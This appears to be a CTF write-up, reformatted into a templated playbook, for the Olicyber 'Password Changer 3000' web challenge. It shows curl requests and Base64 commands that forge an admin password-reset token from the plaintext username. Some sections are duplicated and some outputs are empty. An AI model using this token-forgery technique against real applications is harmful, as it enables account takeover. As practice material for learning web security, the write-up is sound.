# Password Changer 3000

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3099B83A18126FE6`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/11 - PasswordChanger3000/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/11%20-%20PasswordChanger3000/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Can you change the password of the "admin" user? A web application that allows you to change passwords via a token. The token is vulnerable.

## Concept

Let's make a POST request to the home with any user to understand how the site works: The server responds with a 302 Found and redirects us to:

## Objective

Reproduce the documented solution for Password Changer 3000 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Initial Analysis
- Step 1 — Initial Analysis (command 2)
- Step 2 — Token Decoding
- Step 4 — Constructing the token for admin

## Tools

curl

## Phases

### analysis: Step 1 — Initial Analysis

Let's make a POST request to the home with any user to understand how the site works: The server responds with a 302 Found and redirects us to:

```bash
curl -v -X POST http://password-changer.challs.olicyber.it \
  -d "username=test" 2>&1 | grep -E "Location|302"
```

### analysis: Step 1 — Initial Analysis (command 2)

Let's make a POST request to the home with any user to understand how the site works: The server responds with a 302 Found and redirects us to:

Documented artifact:
change-password.php?token=<REDACTED_SECRET>

### exploitation: Step 2 — Token Decoding

Let's immediately decode the token to understand what it contains: Output: The token is simply the username in plaintext, encoded in Base64.

```bash
echo "dGVzdA==" | base64 -d
```

**Expected:** test

### analysis: Step 4 — Constructing the token for admin

Let's construct the token for admin: Output:

```bash
echo -n "admin" | base64
```

### analysis: Step 4 — Constructing the token for admin (command 2)

Let's construct the token for admin: Output:

Documented artifact:
YWRtaW4=

### exploitation: Step 5 — Exploit

We directly visit change-password.php with the forged token: The response contains the flag of the admin user.

```bash
curl "http://password-changer.challs.olicyber.it/change-password.php?token=<REDACTED_SECRET>"
```

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/11 - PasswordChanger3000/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/11%20-%20PasswordChanger3000/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
